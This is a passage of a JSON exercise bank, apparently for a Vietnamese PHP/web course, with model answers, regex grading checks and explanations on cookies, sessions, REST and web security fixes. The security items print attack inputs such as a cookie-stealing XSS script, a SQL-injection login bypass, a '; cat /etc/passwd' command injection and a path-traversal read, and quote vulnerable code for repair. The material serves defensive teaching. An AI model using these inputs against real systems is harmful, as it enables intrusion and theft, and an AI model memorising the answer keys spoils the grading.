     "t": "Tìm user bằng prepared statement",
     "r": "prepare\\("
    },
    {
     "t": "Tạo lại `$_SESSION`",
     "r": "\\$_SESSION\\[[^\\]]+\\]\\s*="
    }
   ],
   "files": [
    {
     "name": "login-part.php",
     "code": "<?php\n// Đặt ngay sau khi password_verify đúng; $row là dòng của người dùng\nif (isset($_POST[\"remember\"])) {\n    $token = bin2hex(random_bytes(32));\n    $hash = hash(\"sha256\", $token);\n    $st = $conn->prepare(\"UPDATE users SET remember_hash = ? WHERE id = ?\");\n    $st->bind_param(\"si\", $hash, $row[\"id\"]);\n    $st->execute();\n    setcookie(\"remember\", $token, array(\n        \"expires\"  => time() + 30 * 24 * 3600,\n        \"path\"     => \"/\",\n        \"httponly\" => true,\n        \"secure\"   => true,\n        \"samesite\" => \"Lax\"\n    ));\n}"
    },
    {
     "name": "info.php",
     "code": "<?php\nsession_start();\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\n\nif (!isset($_SESSION[\"user\"]) && isset($_COOKIE[\"remember\"])) {\n    $hash = hash(\"sha256\", $_COOKIE[\"remember\"]);\n    $st = $conn->prepare(\"SELECT username FROM users WHERE remember_hash = ?\");\n    $st->bind_param(\"s\", $hash);\n    $st->execute();\n    if ($row = $st->get_result()->fetch_assoc()) {\n        session_regenerate_id(true);\n        $_SESSION[\"user\"] = $row[\"username\"];\n    }\n}\nif (!isset($_SESSION[\"user\"])) {\n    header(\"Location: login.php\");\n    exit;\n}\n?>\n<p>Xin chào <?= htmlspecialchars($_SESSION[\"user\"]) ?></p>"
    }
   ],
   "expect": "Đóng trình duyệt, mở lại `info.php`: session đã mất nhưng vẫn vào được nhờ cookie. Sửa cookie thành giá trị khác thì bị chuyển về `login.php`.",
   "why": "**Cách hoạt động:** session mất khi đóng trình duyệt, còn cookie 30 ngày thì ở lại. Server băm token trong cookie rồi so với CSDL; khớp thì tạo session mới.\n• Lưu **bản băm** để lộ CSDL cũng không dùng được token.\n• Tuyệt đối không lưu mật khẩu trong cookie.\n• Khi đăng xuất: xóa cookie và đặt `remember_hash` về NULL.\n• `secure => true` cần HTTPS; khi thử trên `http://localhost` có trình duyệt vẫn nhận, nếu không thì tạm bỏ.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "hit-counter",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.2.2",
   "kind": "php",
   "title": "Đếm số lần truy cập",
   "source": "Slide chương 7 (Session Example 1)",
   "prompt": "Viết một trang PHP hiện:\n1. \"Trong phiên này bạn đã xem trang N lần\" bằng **session**.\n2. \"Lần ghé thăm trước: ngày giờ\" bằng **cookie** sống 30 ngày; lần đầu thì hiện \"Đây là lần đầu bạn ghé thăm\".",
   "checks": [
    {
     "t": "`session_start()` trước mọi HTML",
     "r": "^\\s*<\\?php[\\s\\S]*session_start"
    },
    {
     "t": "Khởi tạo bằng `isset` hoặc `??`",
     "r": "isset\\(\\s*\\$_SESSION|\\?\\?"
    },
    {
     "t": "Tăng biến đếm",
     "r": "\\+\\+|\\+\\s*1"
    },
    {
     "t": "Đọc cookie cũ trước khi ghi",
     "r": "\\$_COOKIE"
    },
    {
     "t": "`setcookie` trước HTML",
     "r": "setcookie\\("
    },
    {
     "t": "Lấy thời gian bằng `date`",
     "r": "date\\("
    }
   ],
   "files": [
    {
     "name": "index.php",
     "code": "<?php\nsession_start();\n$_SESSION[\"n\"] = ($_SESSION[\"n\"] ?? 0) + 1;\n\n$lanTruoc = $_COOKIE[\"last_visit\"] ?? \"\";\nsetcookie(\"last_visit\", date(\"d/m/Y H:i:s\"), time() + 30 * 24 * 3600);\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Đếm lượt xem</title></head>\n<body>\n  <p>Trong phiên này bạn đã xem trang <?= $_SESSION[\"n\"] ?> lần.</p>\n  <?php if ($lanTruoc == \"\"): ?>\n    <p>Đây là lần đầu bạn ghé thăm.</p>\n  <?php else: ?>\n    <p>Lần ghé thăm trước: <?= htmlspecialchars($lanTruoc) ?></p>\n  <?php endif; ?>\n</body>\n</html>"
    }
   ],
   "expect": "Tải lần 1: \"1 lần\", \"Đây là lần đầu bạn ghé thăm\". Tải lần 2: \"2 lần\" và giờ của lần 1.",
   "why": "`$_COOKIE` chỉ chứa giá trị trình duyệt **gửi lên**, nên đọc giá trị cũ vẫn đúng dù đã gọi `setcookie`.\nMọi lệnh gửi header (`session_start`, `setcookie`) phải đứng trước HTML.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "rest-api",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "RESTful API cho products",
   "source": "Lab 04, phần 2 bài 2",
   "prompt": "Viết `api.php` trả về JSON, xử lý theo phương thức HTTP:\n1. `GET api.php`: danh sách; `GET api.php?id=5`: một sản phẩm, không có thì 404.\n2. `POST` body JSON `{\"name\",\"price\"}`: kiểm tra, thêm, trả 201. Sai thì 400.\n3. `PUT api.php?id=5` body JSON: sửa.\n4. `DELETE api.php?id=5`: xóa, trả 204.",
   "checks": [
    {
     "t": "Phân nhánh theo `REQUEST_METHOD`",
     "r": "REQUEST_METHOD"
    },
    {
     "t": "Header JSON",
     "r": "Content-Type:\\s*application/json"
    },
    {
     "t": "Đọc body từ `php://input`",
     "r": "php://input"
    },
    {
     "t": "`json_decode` và `json_encode`",
     "r": "json_decode[\\s\\S]*json_encode|json_encode[\\s\\S]*json_decode"
    },
    {
     "t": "Đặt mã bằng `http_response_code`",
     "r": "http_response_code"
    },
    {
     "t": "Có 201, 400 và 404",
     "r": "(?=[\\s\\S]*201)(?=[\\s\\S]*400)(?=[\\s\\S]*404)"
    },
    {
     "t": "Đủ SELECT, INSERT, UPDATE, DELETE",
     "r": "(?=[\\s\\S]*select)(?=[\\s\\S]*insert)(?=[\\s\\S]*update)(?=[\\s\\S]*delete)"
    },
    {
     "t": "Prepared statement",
     "r": "prepare\\("
    }
   ],
   "files": [
    {
     "name": "api.php",
     "code": "<?php\nheader(\"Content-Type: application/json; charset=utf-8\");\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nmysqli_set_charset($conn, \"utf8mb4\");\n\n$id = (int)($_GET[\"id\"] ?? 0);\n$body = json_decode(file_get_contents(\"php://input\"), true);\n\nfunction tra($code, $data = null) {\n    http_response_code($code);\n    if ($data !== null) echo json_encode($data, JSON_UNESCAPED_UNICODE);\n    exit;\n}\n\nfunction kiemTra($b) {\n    $name = trim($b[\"name\"] ?? \"\");\n    $price = $b[\"price\"] ?? \"\";\n    if (mb_strlen($name) < 5 || mb_strlen($name) > 40 || !is_numeric($price)) {\n        tra(400, array(\"error\" => \"Dữ liệu không hợp lệ\"));\n    }\n    return array($name, $price);\n}\n\nswitch ($_SERVER[\"REQUEST_METHOD\"]) {\n    case \"GET\":\n        if ($id) {\n            $st = $conn->prepare(\"SELECT * FROM products WHERE id = ?\");\n            $st->bind_param(\"i\", $id);\n            $st->execute();\n            $p = $st->get_result()->fetch_assoc();\n            if (!$p) tra(404, array(\"error\" => \"Không tìm thấy\"));\n            tra(200, $p);\n        }\n        $rs = mysqli_query($conn, \"SELECT * FROM products\");\n        tra(200, mysqli_fetch_all($rs, MYSQLI_ASSOC));\n\n    case \"POST\":\n        list($name, $price) = kiemTra($body);\n        $st = $conn->prepare(\"INSERT INTO products (name, price) VALUES (?, ?)\");\n        $st->bind_param(\"sd\", $name, $price);\n        $st->execute();\n        tra(201, array(\"id\" => $conn->insert_id));\n\n    case \"PUT\":\n        list($name, $price) = kiemTra($body);\n        $st = $conn->prepare(\"UPDATE products SET name = ?, price = ? WHERE id = ?\");\n        $st->bind_param(\"sdi\", $name, $price, $id);\n        $st->execute();\n        tra(200, array(\"message\" => \"Đã cập nhật\"));\n\n    case \"DELETE\":\n        $st = $conn->prepare(\"DELETE FROM products WHERE id = ?\");\n        $st->bind_param(\"i\", $id);\n        $st->execute();\n        tra(204);\n\n    default:\n        tra(405, array(\"error\" => \"Phương thức không hỗ trợ\"));\n}"
    }
   ],
   "expect": "POST {\"name\":\"Bút\",\"price\":5000} → 400 {\"error\":\"Dữ liệu không hợp lệ\"} (tên dưới 5 ký tự)\nPOST {\"name\":\"Bàn phím\",\"price\":200000} → 201 {\"id\":12}\nPATCH → 405",
   "why": "• PHP không có `$_PUT` hay `$_DELETE`, nên đọc body từ `php://input`.\n• Hàm `tra()` có `exit` nên không cần `break` sau mỗi case.\n• Mã trả về: 200 thành công, 201 đã tạo, 204 không có nội dung, 400 dữ liệu sai, 404 không thấy, 405 sai phương thức.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "rest-client",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.1.2",
   "kind": "php",
   "title": "Trang gọi REST API bằng fetch",
   "source": "Lab 04, phần 2 bài 2",
   "prompt": "Dùng `api.php` ở bài trước, viết `app.js` gồm 3 hàm:\n1. `taiDanhSach()`: lấy danh sách và vẽ vào `<tbody id=\"ds\">`, mỗi hàng có nút Xóa.\n2. `them()`: lấy ô `#name`, `#price`, gửi POST JSON; thành công thì tải lại danh sách, lỗi thì hiện thông báo của server.\n3. `xoa(id)`: hỏi xác nhận, gửi DELETE rồi tải lại danh sách.",
   "checks": [
    {
     "t": "`fetch(\"api.php\")` và `.json()`",
     "r": "fetch\\([\\s\\S]*\\.json\\(\\)"
    },
    {
     "t": "`method: \"POST\"`",
     "r": "method\\s*:\\s*[\"']POST"
    },
    {
     "t": "Header `Content-Type: application/json`",
     "r": "Content-Type[\"']?\\s*:\\s*[\"']application/json"
    },
    {
     "t": "`body: JSON.stringify(...)`",
     "r": "JSON\\.stringify"
    },
    {
     "t": "Kiểm tra `res.ok` hoặc `res.status`",
     "r": "\\.ok|\\.status"
    },
    {
     "t": "`method: \"DELETE\"`",
     "r": "method\\s*:\\s*[\"']DELETE"
    },
    {
     "t": "`confirm` trước khi xóa",
     "r": "confirm\\("
    },
    {
     "t": "Tránh `innerHTML` với dữ liệu người dùng",
     "r": "textContent|createTextNode|\\.text\\("
    }
   ],
   "files": [
    {
     "name": "app.js",
     "code": "async function taiDanhSach() {\n  const res = await fetch(\"api.php\");\n  const ds = await res.json();\n  const tbody = document.getElementById(\"ds\");\n  tbody.innerHTML = \"\";\n  ds.forEach(p => {\n    const tr = document.createElement(\"tr\");\n    [p.id, p.name, p.price].forEach(v => {\n      const td = document.createElement(\"td\");\n      td.textContent = v;\n      tr.appendChild(td);\n    });\n    const td = document.createElement(\"td\");\n    const btn = document.createElement(\"button\");\n    btn.textContent = \"Xóa\";\n    btn.onclick = () => xoa(p.id);\n    td.appendChild(btn);\n    tr.appendChild(td);\n    tbody.appendChild(tr);\n  });\n}\n\nasync function them() {\n  const res = await fetch(\"api.php\", {\n    method: \"POST\",\n    headers: { \"Content-Type\": \"application/json\" },\n    body: JSON.stringify({\n      name: document.getElementById(\"name\").value,\n      price: document.getElementById(\"price\").value\n    })\n  });\n  const kq = await res.json();\n  if (!res.ok) { alert(kq.error); return; }\n  taiDanhSach();\n}\n\nasync function xoa(id) {\n  if (!confirm(\"Xóa sản phẩm \" + id + \"?\")) return;\n  await fetch(\"api.php?id=\" + id, { method: \"DELETE\" });\n  taiDanhSach();\n}\n\ntaiDanhSach();"
    }
   ],
   "expect": "Thêm và xóa sản phẩm mà trang không tải lại. Tên quá ngắn → alert \"Dữ liệu không hợp lệ\".",
   "why": "`await` chờ kết quả rồi mới chạy dòng sau, chỉ dùng trong hàm `async`. Viết bằng `.then()` cũng được điểm như nhau.\nDELETE trả 204 không có body nên **không** gọi `res.json()`.",
   "lang": [
    "JavaScript"
   ]
  },
  {
   "id": "rest-soap",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.1.1",
   "kind": "text",
   "title": "So sánh REST và SOAP",
   "source": "Lab 04, phần 2 bài 1",
   "prompt": "Trình bày định nghĩa, ưu điểm, nhược điểm của REST và SOAP. Khi nào nên dùng mỗi loại?",
   "checks": [
    {
     "t": "REST dùng phương thức HTTP trên tài nguyên có URL",
     "r": "(?=[\\s\\S]*http)(?=[\\s\\S]*(tài nguyên|url))"
    },
    {
     "t": "REST nhẹ, thường dùng JSON",
     "r": "json"
    },
    {
     "t": "SOAP là giao thức, dùng XML",
     "r": "xml"
    },
    {
     "t": "SOAP nặng hơn nhưng có chuẩn chặt chẽ (WSDL, WS-Security)",
     "r": "wsdl|chặt|chuẩn"
    },
    {
     "t": "Ví dụ khi nào dùng",
     "r": "ngân hàng|di động|công khai|doanh nghiệp|web"
    }
   ],
   "files": [
    {
     "name": "tra-loi.txt",
     "code": "**REST** là một phong cách kiến trúc: mỗi tài nguyên có một URL, thao tác bằng các phương thức HTTP (GET, POST, PUT, DELETE).\n• Ưu điểm: nhẹ, dễ dùng, trả JSON hoặc XML, tận dụng cache của HTTP, gọi được từ trình duyệt và ứng dụng di động.\n• Nhược điểm: không có hợp đồng bắt buộc nên phải có tài liệu riêng; bảo mật chủ yếu dựa vào HTTPS và token.\n\n**SOAP** là một giao thức: mọi thông điệp là XML theo khuôn Envelope – Header – Body, mô tả bằng WSDL.\n• Ưu điểm: hợp đồng rõ ràng, định nghĩa được phương thức bất kỳ, có chuẩn bảo mật WS-Security, chạy được trên nhiều giao thức ngoài HTTP.\n• Nhược điểm: thông điệp dài, chậm hơn, khó dùng trực tiếp từ JavaScript.\n\n**Khi nào dùng:** REST cho web, ứng dụng di động, API công khai. SOAP cho hệ thống doanh nghiệp, ngân hàng cần hợp đồng và bảo mật chặt."
    }
   ],
   "expect": "",
   "why": "Mẹo trả lời: viết thành bảng hoặc từng cặp ý để dễ được điểm từng phần.",
   "lang": [
    "Lý thuyết"
   ]
  },
  {
   "id": "cookie-session",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.2.2",
   "kind": "text",
   "title": "So sánh cookie và session",
   "source": "Lab 04, phần 1 bài 1",
   "prompt": "Nêu nơi lưu, dung lượng, thời gian sống, độ an toàn của cookie và session. Hai cơ chế phối hợp với nhau thế nào? Cho ví dụ dùng mỗi loại.",
   "checks": [
    {
     "t": "Cookie lưu ở trình duyệt, session lưu ở server",
     "r": "trình duyệt[\\s\\S]*server|server[\\s\\S]*trình duyệt"
    },
    {
     "t": "Cookie khoảng 4KB",
     "r": "4\\s*kb"
    },
    {
     "t": "Thời gian sống",
     "r": "hết hạn|đóng trình duyệt|expire|thời hạn"
    },
    {
     "t": "Người dùng sửa được cookie",
     "r": "sửa|xem được|kém an toàn"
    },
    {
     "t": "Session ID nằm trong cookie `PHPSESSID`",
     "r": "phpsessid|session id|mã phiên"
    },
    {
     "t": "Ví dụ cho từng loại",
     "r": "giỏ hàng|đăng nhập|ngôn ngữ|giao diện"
    }
   ],
   "files": [
    {
     "name": "tra-loi.txt",
     "code": "**Cookie:** lưu ở trình duyệt, khoảng 4KB mỗi cookie, sống đến thời hạn đã đặt (không đặt thì mất khi đóng trình duyệt). Người dùng xem và sửa được, nên không chứa thông tin mật.\nVí dụ: ngôn ngữ, giao diện tối, ghi nhớ đăng nhập (chỉ lưu token).\n\n**Session:** lưu ở server, chứa được nhiều dữ liệu, mất khi hết phiên hoặc khi gọi session_destroy(). An toàn hơn nhưng tốn tài nguyên server.\nVí dụ: người dùng đang đăng nhập, giỏ hàng.\n\n**Phối hợp:** session_start() tạo một mã phiên ngẫu nhiên và gửi cho trình duyệt bằng cookie PHPSESSID. Mỗi request sau, trình duyệt gửi lại mã này, server dùng nó để tìm đúng dữ liệu phiên.\n**Rủi ro:** bị trộm mã phiên là bị chiếm tài khoản, nên cần HTTPS, HttpOnly và session_regenerate_id()."
    }
   ],
   "expect": "",
   "why": "Câu này dễ ra dạng giải thích. Ý hay thiếu là **cách hai cơ chế phối hợp** qua `PHPSESSID`.",
   "lang": [
    "Lý thuyết"
   ]
  },
  {
   "id": "fix-xss",
   "group": "Lab 05 – Bảo mật",
   "lo": "L.O.4.3",
   "kind": "php",
   "title": "Sửa lỗ hổng XSS",
   "source": "Lab 05, bài 1–3",
   "prompt": "Đoạn mã sau bị lỗi bảo mật. Hãy:\n1. Chỉ ra lỗ hổng và một chuỗi nhập gây lỗi.\n2. Sửa lại cho an toàn.\n```php\n<?php\n// Hiện lời chào\necho \"<p>Hello \" . $_GET[\"name\"] . \"</p>\";\n\n// Hiện các bình luận lấy từ CSDL\nwhile ($row = mysqli_fetch_assoc($rs)) {\n    echo \"<li>\" . $row[\"message\"] . \"</li>\";\n}\n```",
   "checks": [
    {
     "t": "Gọi đúng tên: Reflected XSS và Stored XSS",
     "r": "reflected[\\s\\S]*stored|stored[\\s\\S]*reflected"
    },
    {
     "t": "Ví dụ chuỗi tấn công",
     "r": "<script|onerror"
    },
    {
     "t": "`htmlspecialchars` cho `$_GET[\"name\"]`",
     "r": "htmlspecialchars\\(\\s*\\$_GET"
    },
    {
     "t": "`htmlspecialchars` cho `$row[\"message\"]`",
     "r": "htmlspecialchars\\(\\s*\\$row"
    },
    {
     "t": "Dùng `ENT_QUOTES`",
     "r": "ENT_QUOTES"
    }
   ],
   "files": [
    {
     "name": "giai-thich.txt",
     "code": "1. echo $_GET[\"name\"]: Reflected XSS. Nhập ?name=<script>alert(document.cookie)</script> thì mã chạy trên máy người mở liên kết.\n2. echo $row[\"message\"]: Stored XSS. Mã độc nằm trong CSDL, ai xem trang cũng bị chạy.\nHậu quả: đánh cắp cookie phiên, giả mạo thao tác, chèn iframe lừa đảo.\nCách sửa: mã hóa ký tự đặc biệt KHI IN RA HTML. Thêm lớp phòng thủ: cookie HttpOnly, header Content-Security-Policy."
    },
    {
     "name": "fixed.php",
     "code": "<?php\n$name = $_GET[\"name\"] ?? \"\";\necho \"<p>Hello \" . htmlspecialchars($_GET[\"name\"] ?? \"\", ENT_QUOTES, \"UTF-8\") . \"</p>\";\n\nwhile ($row = mysqli_fetch_assoc($rs)) {\n    echo \"<li>\" . htmlspecialchars($row[\"message\"], ENT_QUOTES, \"UTF-8\") . \"</li>\";\n}"
    }
   ],
   "expect": "Dòng đầu: Reflected XSS. Vòng lặp: Stored XSS. Sau khi sửa, nhập `<script>alert(1)</script>` chỉ hiện ra chữ, không chạy.",
   "why": "`htmlspecialchars` đổi `<` thành `&lt;`, `\"` thành `&quot;`, nên trình duyệt coi là chữ.\n**Không đủ:** xóa chuỗi `<script>` bằng `str_replace`. Có thể lách bằng `<img src=x onerror=alert(1)>`.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "fix-sqli",
   "group": "Lab 05 – Bảo mật",
   "lo": "L.O.4.3",
   "kind": "php",
   "title": "Sửa lỗ hổng SQL Injection",
   "source": "Lab 05, bài 8",
   "prompt": "Đoạn đăng nhập sau bị SQL Injection. Hãy:\n1. Cho một giá trị `username` giúp đăng nhập mà không cần mật khẩu, và viết ra câu SQL lúc đó.\n2. Sửa lại cho an toàn (giả sử mật khẩu trong CSDL đã băm bằng `password_hash`).\n```php\n$u = $_POST[\"username\"];\n$p = $_POST[\"password\"];\n$sql = \"SELECT * FROM users WHERE username='$u' AND password='$p'\";\n$rs = mysqli_query($conn, $sql);\nif (mysqli_num_rows($rs) > 0) $_SESSION[\"user\"] = $u;\n```",
   "checks": [
    {
     "t": "Chuỗi tấn công dạng `' -- ` hoặc `' OR '1'='1`",
     "r": "'\\s*(--|#|or)"
    },
    {
     "t": "Viết ra câu SQL sau khi chèn",
     "r": "select[\\s\\S]*from\\s+users"
    },
    {
     "t": "`prepare` với dấu `?`",
     "r": "prepare\\([\\s\\S]*\\?"
    },
    {
     "t": "`bind_param`",
     "r": "bind_param|execute\\(\\s*\\["
    },
    {
     "t": "Không ghép biến vào chuỗi SQL",
     "r": "where\\s+username\\s*=\\s*\\?"
    },
    {
     "t": "`password_verify`",
     "r": "password_verify"
    }
   ],
   "files": [
    {
     "name": "giai-thich.txt",
     "code": "Nhập username = admin' --  (sau hai dấu gạch có dấu cách), mật khẩu bất kỳ. Câu SQL thành:\nSELECT * FROM users WHERE username='admin' -- ' AND password='...'\nPhần sau -- là chú thích nên không kiểm tra mật khẩu.\nNguyên nhân: dữ liệu người dùng được ghép thẳng vào câu lệnh, nên được hiểu là mã SQL."
    },
    {
     "name": "fixed.php",
     "code": "<?php\n$u = $_POST[\"username\"] ?? \"\";\n$p = $_POST[\"password\"] ?? \"\";\n\n$st = $conn->prepare(\"SELECT * FROM users WHERE username = ?\");\n$st->bind_param(\"s\", $u);\n$st->execute();\n$row = $st->get_result()->fetch_assoc();\n\nif ($row && password_verify($p, $row[\"password\"])) {\n    session_regenerate_id(true);\n    $_SESSION[\"user\"] = $row[\"username\"];\n} else {\n    echo \"Sai tên đăng nhập hoặc mật khẩu\";\n}"
    }
   ],
   "expect": "Nhập `admin' -- ` (có dấu cách cuối) thì phần kiểm tra mật khẩu thành chú thích.",
   "why": "Prepared statement gửi **câu lệnh** và **dữ liệu** riêng nhau, nên `admin' -- ` chỉ là một cái tên lạ, không tìm thấy ai.\nMật khẩu đã băm nên không so trong SQL được, phải lấy ra rồi `password_verify`.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "csrf-token",
   "group": "Lab 05 – Bảo mật",
   "lo": "L.O.4.3",
   "kind": "php",
   "title": "Chống CSRF cho form đổi mật khẩu",
   "source": "Lab 05, bài 6",
   "prompt": "Viết `change_password.php` cho người đã đăng nhập (`$_SESSION[\"user\"]`):\n1. Tạo CSRF token lưu trong session, đặt vào ô ẩn của form.\n2. Khi POST: token sai thì trả 403 và dừng.\n3. Token đúng thì kiểm tra hai mật khẩu mới khớp nhau, băm rồi UPDATE.",
   "checks": [
    {
     "t": "`session_start()`",
     "r": "session_start"
    },
    {
     "t": "Token bằng `random_bytes`",
     "r": "random_bytes"
    },
    {
     "t": "Ô ẩn `type=\"hidden\"` chứa token",
     "r": "type=[\"']hidden[\"']"
    },
    {
     "t": "So sánh bằng `hash_equals`",
     "r": "hash_equals|==="
    },
    {
     "t": "Trả mã 403",
     "r": "403"
    },
    {
     "t": "`password_hash` mật khẩu mới",
     "r": "password_hash"
    },
    {
     "t": "`UPDATE users ... WHERE`",
     "r": "update\\s+users\\s+set[\\s\\S]*where"
    }
   ],
   "files": [
    {
     "name": "change_password.php",
     "code": "<?php\nsession_start();\nif (!isset($_SESSION[\"user\"])) {\n    header(\"Location: login.php\");\n    exit;\n}\nif (empty($_SESSION[\"csrf\"])) {\n    $_SESSION[\"csrf\"] = bin2hex(random_bytes(32));\n}\n\n$msg = \"\";\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    if (!hash_equals($_SESSION[\"csrf\"], $_POST[\"csrf\"] ?? \"\")) {\n        http_response_code(403);\n        die(\"403 – Yêu cầu không hợp lệ\");\n    }\n    $moi = $_POST[\"moi\"] ?? \"\";\n    if (strlen($moi) < 8 || $moi !== ($_POST[\"nhaplai\"] ?? \"\")) {\n        $msg = \"Mật khẩu phải từ 8 ký tự và khớp nhau\";\n    } else {\n        $conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\n        $hash = password_hash($moi, PASSWORD_DEFAULT);\n        $st = $conn->prepare(\"UPDATE users SET password = ? WHERE username = ?\");\n        $st->bind_param(\"ss\", $hash, $_SESSION[\"user\"]);\n        $st->execute();\n        $msg = \"Đã đổi mật khẩu\";\n    }\n}\n?>\n<p><?= $msg ?></p>\n<form method=\"post\">\n  <input type=\"hidden\" name=\"csrf\" value=\"<?= $_SESSION[\"csrf\"] ?>\">\n  <p>Mật khẩu mới: <input type=\"password\" name=\"moi\"></p>\n  <p>Nhập lại: <input type=\"password\" name=\"nhaplai\"></p>\n  <button type=\"submit\">Đổi mật khẩu</button>\n</form>"
    }
   ],
   "expect": "Trang khác gửi form tới mà không có token → \"403 – Yêu cầu không hợp lệ\".",
   "why": "Trang giả mạo làm trình duyệt gửi kèm cookie phiên được, nhưng **không đọc được token** trong trang của mình, nên request bị từ chối.\nNên thêm ô \"Mật khẩu hiện tại\" như mức Impossible của DVWA.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "safe-upload",
   "group": "Lab 05 – Bảo mật",
   "lo": "L.O.4.3",
   "kind": "php",
   "title": "Upload ảnh an toàn",
   "source": "Lab 05, bài 9; ghi chú bài tập lớn",
   "prompt": "Viết `upload.php`: form tải ảnh lên và xử lý:\n1. Chỉ nhận ảnh JPG, PNG; tối đa 2MB.\n2. Kiểm tra **nội dung** tệp, không tin tên hay kiểu do trình duyệt gửi.\n3. Lưu vào thư mục `uploads/` với tên mới ngẫu nhiên.",
   "checks": [
    {
     "t": "Form có `enctype=\"multipart/form-data\"`",
     "r": "multipart/form-data"
    },
    {
     "t": "`<input type=\"file\">`",
     "r": "type=[\"']file[\"']"
    },
    {
     "t": "Kiểm tra lỗi upload",
     "r": "\\[[\"']error[\"']\\]|UPLOAD_ERR_OK"
    },
    {
     "t": "Giới hạn dung lượng",
     "r": "\\[[\"']size[\"']\\]"
    },
    {
     "t": "Kiểm tra nội dung bằng `getimagesize` hoặc `finfo`",
     "r": "getimagesize|finfo|exif_imagetype"
    },
    {
     "t": "Tên mới ngẫu nhiên",
     "r": "random_bytes|uniqid"
    },
    {
     "t": "`move_uploaded_file` từ `tmp_name`",
     "r": "move_uploaded_file\\([\\s\\S]*tmp_name"
    }
   ],
   "files": [
    {
     "name": "upload.php",
     "code": "<?php\n$msg = \"\";\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\" && isset($_FILES[\"anh\"])) {\n    $f = $_FILES[\"anh\"];\n    $duoi = array(IMAGETYPE_JPEG => \"jpg\", IMAGETYPE_PNG => \"png\");\n\n    if ($f[\"error\"] != UPLOAD_ERR_OK) {\n        $msg = \"Tải lên thất bại\";\n    } elseif ($f[\"size\"] > 2 * 1024 * 1024) {\n        $msg = \"Ảnh tối đa 2MB\";\n    } else {\n        $info = getimagesize($f[\"tmp_name\"]);\n        if (!$info || !isset($duoi[$info[2]])) {\n            $msg = \"Tệp không phải ảnh JPG hoặc PNG\";\n        } else {\n            $ten = bin2hex(random_bytes(16)) . \".\" . $duoi[$info[2]];\n            move_uploaded_file($_FILES[\"anh\"][\"tmp_name\"], \"uploads/\" . $ten);\n            $msg = \"Đã lưu: \" . $ten;\n        }\n    }\n}\n?>\n<p><?= $msg ?></p>\n<form method=\"post\" enctype=\"multipart/form-data\">\n  <input type=\"file\" name=\"anh\" accept=\"image/jpeg,image/png\">\n  <button type=\"submit\">Tải lên</button>\n</form>"
    }
   ],
   "expect": "Đổi đuôi `shell.php` thành `shell.jpg` rồi tải lên → \"Tệp không phải ảnh\". Ảnh thật → lưu với tên dạng `a1b2....jpg`.",
   "why": "• `getimagesize` đọc nội dung thật của tệp; phần tử `[2]` là loại ảnh.\n• Đuôi tệp do **server** quyết định theo loại ảnh, nên không thể lưu ra `.php`.\n• Thuộc tính `accept` chỉ để tiện chọn tệp, không phải bảo mật.\n• Nên cấm chạy PHP trong `uploads/`.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "fix-command-include",
   "group": "Lab 05 – Bảo mật",
   "lo": "L.O.4.3",
   "kind": "php",
   "title": "Sửa Command Execution và File Inclusion",
   "source": "Lab 05, bài 5 và 7",
   "prompt": "Sửa hai đoạn mã sau và nêu ngắn gọn cách tấn công:\n```php\n// 1. ping.php\n$ip = $_POST[\"ip\"];\necho \"<pre>\" . shell_exec(\"ping -c 4 \" . $ip) . \"</pre>\";\n\n// 2. index.php?page=about.php\ninclude($_GET[\"page\"]);\n```",
   "checks": [
    {
     "t": "Nêu cách nối lệnh bằng `;`, `&&` hoặc `|`",
     "r": ";|&&|\\|"
    },
    {
     "t": "Nêu `../` hoặc tệp từ xa",
     "r": "\\.\\./|http"
    },
    {
     "t": "Kiểm tra IP bằng `FILTER_VALIDATE_IP` hoặc `preg_match`",
     "r": "FILTER_VALIDATE_IP|preg_match"
    },
    {
     "t": "Thêm `escapeshellarg`",
     "r": "escapeshellarg"
    },
    {
     "t": "Whitelist trang bằng mảng",
     "r": "in_array|array_key_exists|isset\\(\\s*\\$\\w+\\[|switch"
    },
    {
     "t": "Trang mặc định hoặc 404",
     "r": "404|home"
    }
   ],
   "files": [
    {
     "name": "giai-thich.txt",
     "code": "1. Command injection: nhập 127.0.0.1; cat /etc/passwd thì server chạy thêm lệnh thứ hai.\n2. File inclusion: ?page=../../../etc/passwd đọc tệp hệ thống; nếu cho phép URL thì có thể nạp mã độc từ xa.\nNguyên tắc chung: chỉ chấp nhận giá trị trong danh sách hợp lệ (whitelist)."
    },
    {
     "name": "ping.php",
     "code": "<?php\n$ip = $_POST[\"ip\"] ?? \"\";\nif (!filter_var($ip, FILTER_VALIDATE_IP)) {\n    die(\"Địa chỉ IP không hợp lệ\");\n}\n$out = shell_exec(\"ping -c 4 \" . escapeshellarg($ip));\necho \"<pre>\" . htmlspecialchars((string)$out) . \"</pre>\";"
    },
    {
     "name": "index.php",
     "code": "<?php\n$trang = array(\"home\" => \"home.php\", \"about\" => \"about.php\");\n$page = $_GET[\"page\"] ?? \"home\";\nif (isset($trang[$page])) {\n    include $trang[$page];\n} else {\n    http_response_code(404);\n    echo \"Không tìm thấy trang\";\n}"
    }
   ],
   "expect": "1. Nhập `127.0.0.1; cat /etc/passwd` không chạy được lệnh thứ hai.\n2. `?page=../../../etc/passwd` hiện trang 404.",
   "why": "Đường dẫn tệp lấy từ **mảng do mình viết**, không ghép từ dữ liệu người dùng, nên không có cách nào thoát ra thư mục khác.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "layout-two-col",
   "group": "Câu viết mã trong đề cũ",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Banner và 2 cột có đường kẻ giữa",
